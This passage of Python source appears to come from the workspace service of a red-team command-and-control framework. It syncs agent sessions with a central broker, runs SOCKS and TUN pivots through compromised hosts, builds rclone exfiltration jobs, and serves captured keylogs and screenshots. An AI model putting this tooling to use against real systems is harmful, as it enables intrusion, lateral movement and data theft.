                return handler_self.do_open(connection_factory(http.client.HTTPConnection), request)

        class HttpsHandler(urllib.request.HTTPSHandler):
            def https_open(handler_self, request):
                return handler_self.do_open(connection_factory(http.client.HTTPSConnection), request,
                                            context=handler_self._context)

        class NoRedirect(urllib.request.HTTPRedirectHandler):
            """Keep workspace credentials pinned to the configured central endpoint."""

            def redirect_request(self, req, fp, code, msg, headers, newurl):
                return None

        opener = urllib.request.build_opener(HttpHandler(), HttpsHandler(), NoRedirect())
        data = None
        headers = {"Accept": "application/json"}
        if admin_token:
            headers["Authorization"] = f"Bearer {admin_token}"
        else:
            headers["X-RMM-Workspace"] = self.workspace_id
            headers["X-RMM-Workspace-Token"] = self.workspace_token
        if body is not None:
            data = json.dumps(body, ensure_ascii=False).encode("utf-8")
            headers["Content-Type"] = "application/json"
        request = urllib.request.Request(
            f"{self.base_url}{path}", data=data, headers=headers, method=method,
        )
        try:
            with opener.open(request, timeout=min(timeout, 5.0)) as response:
                content_type = response.headers.get_content_type()
                raw = response.read()
                if content_type == "application/json":
                    try:
                        return response.status, json.loads(raw.decode(errors="replace")), content_type
                    except json.JSONDecodeError:
                        return response.status, {"error": "invalid_upstream_json"}, content_type
                return response.status, raw, content_type
        except urllib.error.HTTPError as exc:
            try:
                raw = exc.read()
                try:
                    payload = json.loads(raw.decode(errors="replace")) if raw else {}
                except json.JSONDecodeError:
                    payload = {"error": raw.decode(errors="replace") or str(exc.reason)}
                return exc.code, payload, "application/json"
            finally:
                exc.close()
        except (urllib.error.URLError, TimeoutError, OSError, http.client.HTTPException) as exc:
            return 0, {"error": "upstream_unreachable", "detail": str(exc)}, "application/json"
        finally:
            with self._socket_lock:
                for connection in owned_sockets:
                    self._sockets.discard(connection)
            for connection in owned_sockets:
                connection.close()


class WorkspaceHTTPServer(ThreadingHTTPServer):
    """Interruptible listener that drains request workers before storage closes."""

    daemon_threads = False

    def __init__(self, *args, **kwargs):
        self._stop_requested = threading.Event()
        self._serving_done = threading.Event()
        self._serving_done.set()
        self._serving_thread = None
        self._request_lock = threading.Lock()
        self._requests: set[socket.socket] = set()
        super().__init__(*args, **kwargs)

    def serve_forever(self, poll_interval=0.2):
        """Poll for requests until stopped without BaseServer's shutdown deadlock."""
        self._serving_thread = threading.current_thread()
        self._serving_done.clear()
        self.timeout = poll_interval
        try:
            while not self._stop_requested.is_set():
                self.handle_request()
        finally:
            self._serving_done.set()

    def shutdown(self):
        """Stop accepting requests; safe before serving and on the serving thread."""
        self._stop_requested.set()
        if self._serving_thread is not threading.current_thread():
            self._serving_done.wait()

    def process_request(self, request, client_address):
        """Track accepted sockets so incomplete clients cannot prevent shutdown."""
        with self._request_lock:
            if self._stop_requested.is_set():
                self.shutdown_request(request)
                return
            self._requests.add(request)
        try:
            super().process_request(request, client_address)
        except BaseException:
            with self._request_lock:
                self._requests.discard(request)
            raise

    def process_request_thread(self, request, client_address):
        """Release accepted-socket tracking when a handler finishes."""
        try:
            super().process_request_thread(request, client_address)
        finally:
            with self._request_lock:
                self._requests.discard(request)

    def handle_error(self, request, client_address):
        """Suppress expected broken-connection diagnostics during shutdown only."""
        if not self._stop_requested.is_set():
            super().handle_error(request, client_address)

    def server_close(self):
        """Interrupt incomplete client requests, then join all request threads."""
        self.shutdown()
        with self._request_lock:
            requests = list(self._requests)
        for request in requests:
            try:
                request.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
        super().server_close()


def serialize_plugin_mutation(method):
    """Serialize local plugin writes and publication against background reconciliation."""
    @wraps(method)
    def serialized(service, path, *args, **kwargs):
        parts = [part.strip().lower() for part in path.strip('/').split('/')]
        plugin_route = (parts[:3] == ['api', 'v1', 'plugins']
                        or parts[:4] in (['api', 'v1', 'assets', 'plugins'], ['api', 'v1', 'assets', 'plugin'])
                        or parts == ['api', 'v1', 'plugin-releases', 'install'])
        if plugin_route:
            with service._plugin_lock:
                return method(service, path, *args, **kwargs)
        return method(service, path, *args, **kwargs)
    return serialized


class WorkspaceService:
    """Coordinate local persistence, central synchronization, and local pivots."""

    def __init__(
        self,
        central_url: str,
        workspace_id: str,
        workspace_token: str,
        data_dir: str | os.PathLike[str] = DEFAULT_DATA_DIR,
        bind: str = DEFAULT_BIND,
        port: int = DEFAULT_PORT,
        local_token: str = "",
        tun_helper: str = "",
        auto_claim: bool = False,
        poll_interval: float = 1.0,
    ):
        self.workspace_id = workspace_id
        self.local_token = local_token.strip()
        self.bind = bind
        self.port = int(port)
        self.auto_claim = bool(auto_claim)
        self.poll_interval = max(0.2, float(poll_interval))
        self._stop_event = threading.Event()
        self._stop_lock = threading.Lock()
        self._plugin_lock = threading.RLock()
        self._closed = False
        self.store = WorkspaceStore(data_dir, workspace_id)
        try:
            self.settings = active_store("workspace", self.store.data_dir / "settings.json")
            self.upstream = WorkspaceUpstream(central_url, workspace_id, workspace_token)
            helper_path = tun_helper.strip() or settings_getenv("RMM_WORKSPACE_TUN_HELPER", "tools/rmm-tun")
            self.pivots = WorkspacePivotManager(
                helper_path,
                self._submit_pivot_tasks,
                self._fetch_pivot_responses,
                self.log,
            )
        except BaseException:
            self.store.close()
            raise
        self._running = True
        self._sync_thread = threading.Thread(target=self._sync_loop, name="workspace-sync", daemon=True)
        self._bloodhound_thread = threading.Thread(target=self._bloodhound_loop, name="workspace-bloodhound", daemon=True)
        self._plugin_thread = threading.Thread(target=self._plugin_sync_loop, name="workspace-plugins", daemon=True)
        self.http_server: ThreadingHTTPServer | None = None

    def log(self, message: str, level: str = "INFO") -> None:
        """Write workspace service lifecycle messages to stdout."""
        print(f"[{level}] {message}", flush=True)

    def _submit_pivot_tasks(self, session_id: str, channel: str, tasks: list[dict[str, Any]]) -> bool:
        """Forward one local pivot task batch to the central broker."""
        status, _payload, _content_type = self.upstream.request(
            "POST", f"/api/v1/workspace/sessions/{urllib.parse.quote(session_id)}/{channel}/tasks", {"tasks": tasks}
        )
        return status == 200

    def _fetch_pivot_responses(self, session_id: str, channel: str) -> list[dict[str, Any]]:
        """Fetch raw agent responses for one local pivot channel."""
        status, payload, _content_type = self.upstream.request(
            "GET", f"/api/v1/workspace/sessions/{urllib.parse.quote(session_id)}/{channel}/responses"
        )
        if status != 200 or not isinstance(payload, dict):
            return []
        responses = payload.get("responses")
        return responses if isinstance(responses, list) else []

    def _sync_plugin_asset(self, row: dict[str, Any] | None, *, diagnose: bool = False) -> bool:
        """Publish the current authoritative version, never a stale caller snapshot."""
        with self._plugin_lock:
            if not isinstance(row, dict) or not row.get('name'):
                return False
            current = next((item for item in self.store.asset_list('plugins') if item['name'] == row['name']), None)
            return self._publish_plugin_asset(current or {'name': row['name'], 'enabled': False}, removed=current is None, diagnose=diagnose)

    def _publish_plugin_asset(self, row: dict[str, Any] | None, *, removed: bool = False, diagnose: bool = False) -> bool:
        """Send one snapshot while the caller holds the plugin mutation lock."""
        if not isinstance(row, dict) or not row.get("name"):
            return False
        payload: dict[str, Any] = {
            "name": row["name"],
            "enabled": bool(row.get("enabled", True)) and not removed,
            "sha256": row.get("sha256"),
        }
        if payload['enabled']:
            try:
                payload["content_b64"] = base64.b64encode(
                    self.store.asset_store.read("plugins", row["name"], enabled_only=False)
                ).decode("ascii")
            except AssetError:
                return False
        status, _response, _content_type = self.upstream.request(
            "POST", "/api/v1/workspace/assets/plugins", payload
        )
        if status != 200 and diagnose:
            raise PluginRuntimeSyncError(status, len(json.dumps(payload).encode("utf-8")))
        return status == 200

    def _sync_workspace_plugins(self) -> None:
        """Repair missing or stale owner cache entries without resending unchanged bytes."""
        with self._plugin_lock:
            metadata_path = self.store.asset_store.metadata_path
            if metadata_path.exists():
                # A corrupt inventory must not look like an intentional empty store.
                metadata = json.loads(metadata_path.read_text(encoding='utf-8'))
                if not isinstance(metadata, dict) or any(not isinstance(value, dict) for value in metadata.values()):
                    raise AssetError('Invalid asset inventory; refusing plugin cache reconciliation')
                for key, value in metadata.items():
                    if key.startswith('plugins/') and (value.get('kind') != 'plugins'
                            or key != 'plugins/' + str(value.get('name', ''))
                            or not isinstance(value.get('enabled', True), bool)
                            or not re.fullmatch(r'[a-f0-9]{64}', str(value.get('sha256', '')))):
                        raise AssetError('Invalid plugin inventory; refusing plugin cache reconciliation')
            status, payload, _ = self.upstream.request('GET', '/api/v1/plugins')
            if status != 200 or not isinstance(payload, dict) or not isinstance(payload.get('plugins'), list):
                return
            remote = {row['name']: row for row in payload['plugins'] if isinstance(row, dict) and isinstance(row.get('name'), str)}
            local = {row['name']: row for row in self.store.asset_list('plugins')}
            for name in sorted(set(remote) | set(local)):
                if not self._running:
                    return
                row = local.get(name)
                cached = remote.get(name)
                if row and row.get('enabled', True):
                    if cached and cached.get('sha256') == row.get('sha256'):
                        continue
                    self._publish_plugin_asset(row)
                elif cached:
                    self._publish_plugin_asset({'name': name, 'enabled': False}, removed=True)

    def _plugin_sync_loop(self):
        """Retry cache reconciliation independently of session/event synchronization."""
        while self._running:
            try:
                self._sync_workspace_plugins()
            except Exception:
                if self._running:
                    self.log('Workspace plugin cache reconciliation failed; retrying in 30 seconds.', 'WARNING')
            self._stop_event.wait(30)

    def _resolve_local_session_id(self, ref: str) -> str | None:
        """Resolve an API session reference using workspace-local state."""
        session = self.store.resolve_session(ref, active_only=True)
        return str(session["id"]) if session else None

    def sync_once(self) -> None:
        """Synchronize sessions, events, and central pivot state once."""
        if not self._running:
            return
        if self.auto_claim:
            status, payload, _ = self.upstream.request("GET", "/api/v1/workspace/candidates")
            if status == 200 and isinstance(payload, dict):
                for candidate in payload.get("sessions", []):
                    if not self._running:
                        return
                    session_id = candidate.get("id") if isinstance(candidate, dict) else None
                    if session_id:
                        self.upstream.request("POST", "/api/v1/workspace/claims", {"session_id": session_id})

        status, payload, _ = self.upstream.request("GET", "/api/v1/workspace/sessions")
        if not self._running or status != 200 or not isinstance(payload, dict):
            return
        records = payload.get("sessions")
        if not isinstance(records, list):
            return
        self.store.sync_sessions(records)

        cursor = self.store.get_cursor()
        epoch = self.store.get_event_epoch()
        status, payload, _ = self.upstream.request(
            "GET", f"/api/v1/workspace/events?since={cursor}&limit=1000&epoch={urllib.parse.quote(epoch)}"
        )
        if self._running and status == 200 and isinstance(payload, dict):
            incoming_epoch = payload.get('epoch', epoch)
            if not isinstance(incoming_epoch, str):
                return
            if incoming_epoch != epoch:
                cursor = 0
            if payload.get("reset_required"):
                self.log("Central event stream restarted or overflowed; inspect continuity of local history", "WARNING")
            for envelope in payload.get("events", []):
                if not isinstance(envelope, dict):
                    continue
                event = envelope.get("event")
                session_id = str(envelope.get("session_id") or "")
                try:
                    event_cursor = int(envelope['cursor'])
                except (KeyError, TypeError, ValueError):
                    continue
                if session_id and isinstance(event, dict):
                    local_event = self.store.apply_stream_event(session_id, event, incoming_epoch, event_cursor)
                    if local_event is not None:
                        self._advance_embedding_run(session_id, local_event)
                cursor = max(cursor, event_cursor)
            self.store.set_event_checkpoint(incoming_epoch, cursor)

        self._sync_pivot_state()

    def _sync_pivot_state(self) -> None:
        """Recreate local listeners after a workspace service restart."""
        if not self._running:
            return
        status, payload, _ = self.upstream.request("GET", "/api/v1/socks")
        if self._running and status == 200 and isinstance(payload, dict):
            active = {str(row.get("session_id")): row for row in payload.get("relays", []) if isinstance(row, dict)}
            for row in self.pivots.list_socks_status():
                session_id = str(row.get("session_id") or "")
                if session_id and session_id not in active:
                    self.pivots.stop_socks(session_id)
            for session_id, row in active.items():
                if self.store.is_session_killed(session_id):
                    self.pivots.end_session(session_id)
                    continue
                if not self.pivots.socks_active(session_id):
                    try:
                        self.pivots.start_socks(
                            session_id,
                            port=int(row.get("port") or 1080),
                            bind_host=str(row.get("bind_host") or "127.0.0.1"),
                        )
                    except Exception as exc:
                        self.log(f"Cannot restore local SOCKS for {session_id[:8]}: {exc}", "WARNING")

        status, payload, _ = self.upstream.request("GET", "/api/v1/tun")
        if self._running and status == 200 and isinstance(payload, dict):
            active = {str(row.get("session_id")): row for row in payload.get("relays", []) if isinstance(row, dict)}
            for row in self.pivots.list_tun_status():
                session_id = str(row.get("session_id") or "")
                if session_id and session_id not in active:
                    self.pivots.stop_tun(session_id)
            for session_id, row in active.items():
                if self.store.is_session_killed(session_id):
                    self.pivots.end_session(session_id)
                    continue
                if not self.pivots.tun_active(session_id):
                    try:
                        self.pivots.start_tun(session_id, row)
                    except Exception as exc:
                        self.log(f"Cannot restore local TUN for {session_id[:8]}: {exc}", "WARNING")

    def _sync_loop(self) -> None:
        """Run periodic central synchronization until service shutdown."""
        while self._running:
            try:
                self.sync_once()
            except Exception as exc:
                if self._running:
                    self.log(f"Workspace sync failed: {exc}", "WARNING")
            self._stop_event.wait(self.poll_interval)

    def bloodhound_sync_once(self):
        """Execute one scoped central AI request locally and return its cached reply."""
        if not self._running:
            return
        status, payload, _ = self.upstream.request("GET", "/api/v1/workspace/bloodhound/requests", timeout=5)
        if not self._running or status != 200 or not isinstance(payload, dict) or not isinstance(payload.get("requests"), list):
            return
        for task in payload.get("requests", [])[:1]:
            def operator(method, path, payload, qs):
                """Dispatch verified relay paths locally, without fallback to the central proxy."""
                if method == 'GET':
                    return self.get_json(path, qs)
                if method == 'POST':
                    return self.post_json(path, payload)
                if method == 'PATCH':
                    return self.patch_json(path, payload)
                if method == 'DELETE':
                    return self.delete_json(path)
                return None
            code, result = execute_workspace_request(self.store.data_dir / "bloodhound", task, operator=operator)
            self.upstream.request("POST", "/api/v1/workspace/bloodhound/requests/" + task["id"],
                                  {"status": code, "payload": result}, timeout=5)

    def _bloodhound_loop(self):
        """Keep slow CE calls off the session and pivot synchronization thread."""
        while self._running:
            try:
                self.bloodhound_sync_once()
            except Exception:
                if self._running:
                    self.log("BloodHound workspace relay unavailable; pending requests are retained.", "WARNING")
            self._stop_event.wait(self.poll_interval)

    def start(self) -> ThreadingHTTPServer:
        """Start the local HTTP service and its synchronization thread."""
        if self._stop_event.is_set():
            raise RuntimeError("workspace service is stopped")
        if self.http_server is not None:
            return self.http_server
        try:
            handler = type("BoundWorkspaceHandler", (WorkspaceRequestHandler,), {"service": self})
            self.http_server = WorkspaceHTTPServer((self.bind, self.port), handler)
            self.port = int(self.http_server.server_address[1])
            self._sync_thread.start()
            self._bloodhound_thread.start()
            self._plugin_thread.start()
            from rmm_exegol_runtime import get_runtime
            get_runtime(self.store.data_dir / "bloodhound").ensure()
        except BaseException:
            self.stop()
            raise
        self.log(f"Workspace {self.workspace_id} listening on {self.bind}:{self.port}", "SUCCESS")
        return self.http_server

    def serve_forever(self) -> None:
        """Start and run the local HTTP server until interrupted."""
        try:
            server = self.start()
            server.serve_forever()
        except KeyboardInterrupt:
            pass
        finally:
            self.stop()

    def request_stop(self) -> None:
        """Signal shutdown without blocking a signal handler on worker threads."""
        if not self._running:
            return
        self._running = False
        self._stop_event.set()
        if self.http_server is not None:
            self.http_server._stop_requested.set()

    def stop(self) -> None:
        """Stop HTTP, synchronization, pivot listeners, and local storage."""
        self.request_stop()
        with self._stop_lock:
            if self._closed:
                return
            self.upstream.close()
            from rmm_exegol_runtime import get_runtime
            get_runtime(self.store.data_dir / "bloodhound").stop()
            try:
                if self.http_server:
                    self.http_server.server_close()
                    self.http_server = None
            finally:
                try:
                    self.pivots.stop_all()
                finally:
                    if self._sync_thread.is_alive() and self._sync_thread is not threading.current_thread():
                        self._sync_thread.join()
                    if self._plugin_thread.is_alive() and self._plugin_thread is not threading.current_thread():
                        self._plugin_thread.join()
                    if self._bloodhound_thread.is_alive() and self._bloodhound_thread is not threading.current_thread():
                        self._bloodhound_thread.join()
                    self.store.close()
                    self._closed = True

    def _local_authorized(self, handler: BaseHTTPRequestHandler, qs: dict[str, list[str]]) -> bool:
        """Authenticate the local browser or CLI token when configured."""
        if not self.local_token:
            return True
        auth = handler.headers.get("Authorization", "")
        token = auth[7:].strip() if auth.startswith("Bearer ") else handler.headers.get("X-RMM-Token", "").strip()
        if not token:
            token = qs.get("token", [""])[0].strip()
        return hmac.compare_digest(token.encode(), self.local_token.encode())

    def _proxy(self, method: str, path: str, body: dict[str, Any] | None = None, timeout: float = 30):
        """Forward a non-local API call to the central broker."""
        return self.upstream.request(method, path, body, timeout=timeout)

    def _central_admin_request(self, method: str, path: str, body: dict[str, Any] | None = None):
        """Forward only central settings and profile operations with the administrator credential."""
        allowed = {("GET", "/api/v1/settings"), ("PATCH", "/api/v1/settings"),
                   ("POST", "/api/v1/profile")}
        if (method, path) not in allowed:
            return 403, {"error": "administrator_operation_not_allowed"}, "application/json"
        if not self.local_token:
            return 403, {"error": "workspace_authentication_required", "detail": "Configure a local workspace operator token and restart the workspace before enabling central administration."}, "application/json"
        token = settings_getenv("RMM_CENTRAL_ADMIN_TOKEN", "").strip()
        if not token:
            return 403, {"error": "central_admin_token_not_configured", "detail": "Configure the central administrator token in workspace service settings and restart the workspace."}, "application/json"
        return self.upstream.request(method, path, body, timeout=45, admin_token=token)

    def _rclone_config(self) -> dict[str, Any]:
        """Return local profiles combined with central execution capabilities."""
        load_error = None
        try:
            profiles = self.store.rclone_profiles() if hasattr(self, "store") else load_profiles()
        except RcloneConfigError as exc:
            profiles, load_error = {}, str(exc)
        config = rclone_public_config(
            profiles=profiles,
            default_profile=get_rclone_default_profile(),
        )
        status, payload, _content_type = self._proxy("GET", "/api/v1/rclone/capabilities")
        if status == 200 and isinstance(payload, dict):
            config["rclone_binary"] = bool(payload.get("rclone_binary"))
            config["rclone_binary_path"] = None
            config["rclone_plugin"] = payload.get("rclone_plugin")
        else:
            config["rclone_binary"] = False
            config["rclone_binary_path"] = None
            config["rclone_plugin"] = None
        config["workspace_local"] = True
        config["profiles_scope"] = "workspace"
        if hasattr(self, 'store'):
            config['profiles_directory'] = str(self.store.assets.root / 'rclone')
            config['profiles_source'] = 'registered enabled workspace assets; loose files are ignored'
        if load_error:
            config['load_error'] = load_error
        return config

    def _workspace_exfil_job(
        self,
        session: dict[str, Any],
        remote_path: str,
        profile_name: str,
        dest: str | None,
        mode: str,
    ) -> tuple[dict[str, Any], dict[str, Any]]:
        """Build one workspace-owned rclone job and its public status."""
        mode = (mode or "auto").strip().lower()
        if mode not in {"auto", "plugin", "binary"}:
            raise ValueError("exfil mode must be auto, plugin, or binary")
        profiles = self.store.rclone_profiles() if hasattr(self, "store") else load_profiles()
        config = self._rclone_config()
        plugin_ready = bool(
            config.get("rclone_plugin")
            and str(session.get("agent_type") or "").lower() == "go"
            and "pe" in (session.get("capabilities") or [])
        )
        if mode in {"auto", "plugin"} and plugin_ready:
            job = {
                "plugin_job": build_plugin_exfil_job(
                    remote_path,
                    profile_name,
                    dest=dest,
                    profiles=profiles,
                    max_bytes=config.get("max_bytes"),
                ),
                "max_bytes": config.get("max_bytes"),
            }
            return job, config
        if mode == "plugin":
            raise ValueError("rclone plugin unavailable for this agent or workspace")
        if not config.get("rclone_binary"):
            raise RcloneConfigError(
                "rclone binary bootstrap is unavailable on the central control plane"
            )
        job = {
            "binary_payload": build_exfil_payload(
                remote_path,
                profile_name,
                dest=dest,
                profiles=profiles,
                max_bytes=config.get("max_bytes"),
            ),
            "max_bytes": config.get("max_bytes"),
        }
        return job, config

    def _local_session(self, ref: str) -> dict[str, Any] | None:
        """Resolve a local session row for API and pivot handlers."""
        return self.store.resolve_session(ref, active_only=True)

    def _queue_embedding_request(self, ref, request):
        """Forward one validated embedding request to the central broker."""
        session = self._local_session(ref)
        if not session:
            return 404, {"error": "session_not_found"}
        if session.get("agent_type") != "go" or "pe" not in session.get("capabilities", []):
            return 409, {"error": "requires_go_agent_with_pe_support"}
        status, catalog, _ = self._proxy("GET", "/api/v1/plugins")
        if status != 200:
            return status, {"error": "embedding_plugin_catalog_unavailable"}
        plugins = catalog.get("plugins") if isinstance(catalog, dict) else None
        if not isinstance(plugins, list):
            return 502, {"error": "embedding_plugin_catalog_unavailable"}
        if not any(isinstance(row, dict) and row.get("name") == request["plugin"] for row in plugins):
            return 409, {"error": "embedding_plugin_unavailable", "required_plugin": request["plugin"],
                         "message": "Install the current autonomous embeddings DLL in this workspace. Do not substitute another DLL or use the plugin command envelope."}
        status, payload, _ = self._proxy("POST", f"/api/v1/sessions/{session['id']}/pe", request)
        return status, payload

    def _advance_embedding_run(self, session_id, event):
        """Queue a plugin continuation after a matching workspace output event."""
        try:
            self.store.embeddings.advance_run(session_id, event, self._queue_embedding_request)
        except Exception:
            self.log("Automatic embedding continuation failed; inspect the run status.", "WARNING")

    def _embedding_api(self, method, parts, body=None):
        """Keep profiles and selected result collections in the local workspace."""
        def queue(ref, request):
            """Forward only a resolved execution request to the central broker."""
            return self._queue_embedding_request(ref, request)

        def event(ref, event_id):
            """Resolve an exact event from local owned session history."""
            session = self.store.resolve_session(ref)
            if not session:
                return None, None
            rows = self.store.get_events(session["id"], since=event_id - 1, limit=1)
            return session["id"], next((e for e in rows or [] if e.get("id") == event_id), None)

        status, payload = embedding_api(
            self.store.embeddings, method, parts, body, queue, event,
            resolve=self._resolve_local_session_id,
        )
        return status, payload, "application/json"

    def get_json(self, path: str, qs: dict[str, list[str]]) -> tuple[int, Any, str] | None:
        """Handle local JSON GET endpoints or return ``None`` for proxying."""
        parts = [part for part in path[len("/api/v1/"):].split("/") if part] if path.startswith("/api/v1/") else []
        if parts[:2] == ["ai", "jobs"]:
            upstream_path = path
            if len(parts) == 2 and "session_id" in qs:
                upstream_path += "?" + urllib.parse.urlencode({"session_id": qs["session_id"][0]})
            elif len(parts) == 5 and parts[3] == "evidence":
                page = {key: qs[key][0] for key in ("offset", "limit") if key in qs}
                if page:
                    upstream_path += "?" + urllib.parse.urlencode(page)
            return self._proxy("GET", upstream_path)
        if parts == ["settings"]:
            status, payload = settings_api(self.settings, "GET")
            return status, payload, "application/json"
        if parts == ["central", "settings"]:
            return self._central_admin_request("GET", "/api/v1/settings")
        if parts and parts[0] == "embeddings":
            return self._embedding_api("GET", parts)
        if parts == ["plugin-releases"]:
            status, payload = plugin_release_api(self.store.asset_store, "GET", tag=qs.get("tag", ["latest"])[0], source=qs.get("source", ["default"])[0])
            return status, payload, "application/json"
        if parts == ["plugin-sources"]:
            status, payload = plugin_sources_api(self.store.asset_store.root, "GET")
            return status, payload, "application/json"
        if path == "/api/v1/health":
            return 200, {"status": "ok", "sessions": len(self.store.list_sessions()), "workspace_id": self.workspace_id}, "application/json"
        if parts == ["ui", "config"]:
            try:
                config = self.store.get_ui_state()
            except UiStateError as exc:
                return 500, {"error": "ui_state_invalid", "detail": str(exc)}, "application/json"
            return (
                200,
                {
                    "config": config or {},
                    "exists": config is not None,
                    "storage": "sqlite",
                    "scope": "workspace",
                },
                "application/json",
            )
        if parts == ["sessions"]:
            return 200, {"sessions": self.store.list_sessions()}, "application/json"
        if len(parts) == 2 and parts[0] == "sessions":
            session = self._local_session(parts[1]) or self.store.resolve_session(parts[1])
            return (200, {"session": session}, "application/json") if session else (404, {"error": "session_not_found"}, "application/json")
        if len(parts) == 3 and parts[0] == "sessions" and parts[2] == "events":
            try:
                since = int(qs.get("since", ["0"])[0] or 0)
                limit = int(qs.get("limit", ["100"])[0] or 100)
            except ValueError:
                return 400, {"error": "invalid_cursor"}, "application/json"
            events = self.store.get_events(parts[1], since=since, limit=limit, forward=qs.get("forward", ["0"])[0] == "1")
            return (200, {"events": events, "progress": self.store.get_progress(parts[1])}, "application/json") if events is not None else (404, {"error": "session_not_found"}, "application/json")
        if len(parts) == 3 and parts[0] == "sessions" and parts[2] == "downloads":
            downloads = self.store.list_downloads(parts[1])
            session = self.store.resolve_session(parts[1])
            return (200, {"session_id": session["id"], "downloads": downloads or []}, "application/json") if downloads is not None and session else (404, {"error": "session_not_found"}, "application/json")
        if parts == ["history"]:
            rows = self.store.list_history()
            return 200, {"sessions": rows, "count": len(rows)}, "application/json"
        if len(parts) == 2 and parts[0] == "history":
            meta = self.store.history_meta(parts[1])
            return (200, {"session": meta}, "application/json") if meta else (404, {"error": "session_not_found"}, "application/json")
        if len(parts) == 3 and parts[0] == "history" and parts[2] == "events":
            try:
                since = int(qs.get("since", ["0"])[0] or 0)
                limit = int(qs.get("limit", ["500"])[0] or 500)
            except ValueError:
                return 400, {"error": "invalid_cursor"}, "application/json"
            events = self.store.get_events(parts[1], since=since, limit=limit, forward=qs.get("forward", ["0"])[0] == "1")
            session = self.store.history_meta(parts[1])
            return (200, {"session_id": session["id"], "events": events or []}, "application/json") if session else (404, {"error": "session_not_found"}, "application/json")
        if parts == ["socks"]:
            rows = self.pivots.list_socks_status()
            return 200, {"count": len(rows), "relays": rows}, "application/json"
        if parts == ["tun"]:
            rows = self.pivots.list_tun_status()
            return 200, {"count": len(rows), "relays": rows}, "application/json"
        if parts == ["rclone", "config"]:
            return 200, self._rclone_config(), "application/json"
        if parts == ["assets"]:
            rows = self.store.asset_list()
            return 200, {"assets": rows, "count": len(rows), "workspace_local": True}, "application/json"
        if len(parts) == 2 and parts[0] == "assets":
            try:
                kind = parts[1]
                rows = self.store.asset_list(kind)
            except AssetError as exc:
                return 400, {"error": str(exc)}, "application/json"
            return 200, {"assets": rows, "count": len(rows), "workspace_local": True}, "application/json"
        if parts == ["plugins"]:
            # The central broker owns the runtime plugin inventory, including
            # artifacts seeded in its persistent volume and workspace copies.
            # The workspace service still owns URL-installed source metadata.
            return self._proxy("GET", path)
        if parts == ["ai", "skills"]:
            skills = self.store.list_skills()
            return 200, {"skills": skills, "count": len(skills), "workspace_local": True}, "application/json"
        if len(parts) == 4 and parts[0] == "sessions" and parts[2:4] == ["ai", "chat"]:
            sid, messages = self.store.get_ai_chat(parts[1])
            return (200, {"session_id": sid, "messages": messages or [], "count": len(messages or [])}, "application/json") if sid else (404, {"error": "session_not_found"}, "application/json")
        if parts == ["artifacts"]:
            kind = (qs.get("kind", ["downloads"])[0] or "downloads").strip().lower()
            try:
                artifacts = self.store.list_artifacts(kind)
            except ValueError as exc:
                return 400, {"error": "invalid_artifact_kind", "detail": str(exc)}, "application/json"
            return 200, {"kind": kind, "count": len(artifacts), "artifacts": artifacts, "workspace_local": True}, "application/json"
        if len(parts) == 3 and parts[0] == "artifacts":
            if parts[1] in {"agent-builds", "agent-deploy"}:
                return None
            path_obj = self.store.artifact_path(parts[1], parts[2])
            if not path_obj:
                return 404, {"error": "not_found"}, "application/json"
            content_types = {
                "screenshots": "image/png",
                "keylogs": "text/plain; charset=utf-8",
            }
            return 200, path_obj.read_bytes(), content_types.get(parts[1], "application/octet-stream")
        return None

    @serialize_plugin_mutation
    def post_json(self, path: str, body: dict[str, Any]) -> tuple[int, Any, str] | None:
        """Handle local pivot and AI persistence endpoints or return ``None``."""
        parts = [part for part in path[len("/api/v1/"):].split("/") if part] if path.startswith("/api/v1/") else []
        if parts == ["central", "profile"]:
            return self._central_admin_request("POST", "/api/v1/profile", body)
        if parts == ["bloodhound"]:
            status, payload = bloodhound_api(self.store.data_dir / "bloodhound", body)
            return status, payload, "application/json"
        if parts and parts[0] == "embeddings":
            return self._embedding_api("POST", parts, body)
        if parts == ["plugin-releases", "install"]:
            status, payload = plugin_release_api(self.store.asset_store, "POST", body=body,
                                                 publish=lambda row: self._sync_plugin_asset(row, diagnose=True))
            return status, payload, "application/json"
        if len(parts) == 2 and parts[0] == "plugin-sources":
            status, payload = plugin_sources_api(self.store.asset_store.root, "POST", urllib.parse.unquote(parts[1]), body)
            return status, payload, "application/json"
        asset_kind = None
        if len(parts) == 2 and parts[0] == "assets":
            asset_kind = parts[1]
        elif parts == ["plugins"]:
            asset_kind = "plugins"
        elif parts == ["ai", "skills"]:
            asset_kind = "skills"
        elif parts == ["rclone", "profiles"]:
            asset_kind = "rclone"
        if asset_kind:
            try:
                name = str(body.get("name") or "").strip()
                content_b64 = body.get("content_b64")
                if content_b64 is not None:
                    content = decode_asset_content(content_b64, max_bytes=MAX_LOCAL_BODY)
                    if not name:
                        raise AssetError("uploaded asset name is required")
                    row = self.store.asset_store.add_bytes(
                        asset_kind,
                        name,
                        content,
                        enabled=bool(body.get("enabled", True)),
                    )
                else:
                    url = str(body.get("url") or "").strip()
                    if not url:
                        return 400, {"error": "missing_url_or_content"}, "application/json"
                    row = self.store.asset_store.add_url(
                        asset_kind,
                        url,
                        name=name,
                        enabled=bool(body.get("enabled", True)),
                    )
            except AssetError as exc:
                return 400, {"error": str(exc)}, "application/json"
            if row.get('kind') == "plugins" and not self._sync_plugin_asset(row):
                return 502, {"error": "central_plugin_cache_sync_failed", "asset": row}, "application/json"
            return 201, {"ok": True, "asset": row, "workspace_local": True}, "application/json"
        if len(parts) == 3 and parts[0] == "sessions" and parts[2] == "socks":
            session = self._local_session(parts[1])
            if not session:
                return 404, {"error": "session_not_found"}, "application/json"
            if body.get("stop"):
                result = self._proxy("POST", path, body)
                if result[0] == 200:
                    self.pivots.stop_socks(session["id"])
                return result
            status, payload, content_type = self._proxy("POST", path, body)
            if status != 200:
                return status, payload, content_type
            try:
                local = self.pivots.start_socks(session["id"], int(body.get("port", 1080)), str(body.get("bind_host", "127.0.0.1")))
            except Exception as exc:
                self._proxy("POST", path, {"stop": True})
                return 503, {"error": "workspace_socks_start_failed", "detail": str(exc)}, "application/json"
            response = dict(payload) if isinstance(payload, dict) else {}
            response.update({"socks_url": local["socks_url"], "socks": local, "workspace_local": True})
            return 200, response, "application/json"
        if len(parts) == 3 and parts[0] == "sessions" and parts[2] == "tun":
            session = self._local_session(parts[1])
            if not session:
                return 404, {"error": "session_not_found"}, "application/json"
            if body.get("stop"):
                result = self._proxy("POST", path, body)
                if result[0] == 200:
                    self.pivots.stop_tun(session["id"])
                return result
            status, payload, content_type = self._proxy("POST", path, body)
            if status != 200:
                return status, payload, content_type
            try:
                local = self.pivots.start_tun(session["id"], body)
            except Exception as exc:
                self._proxy("POST", path, {"stop": True})
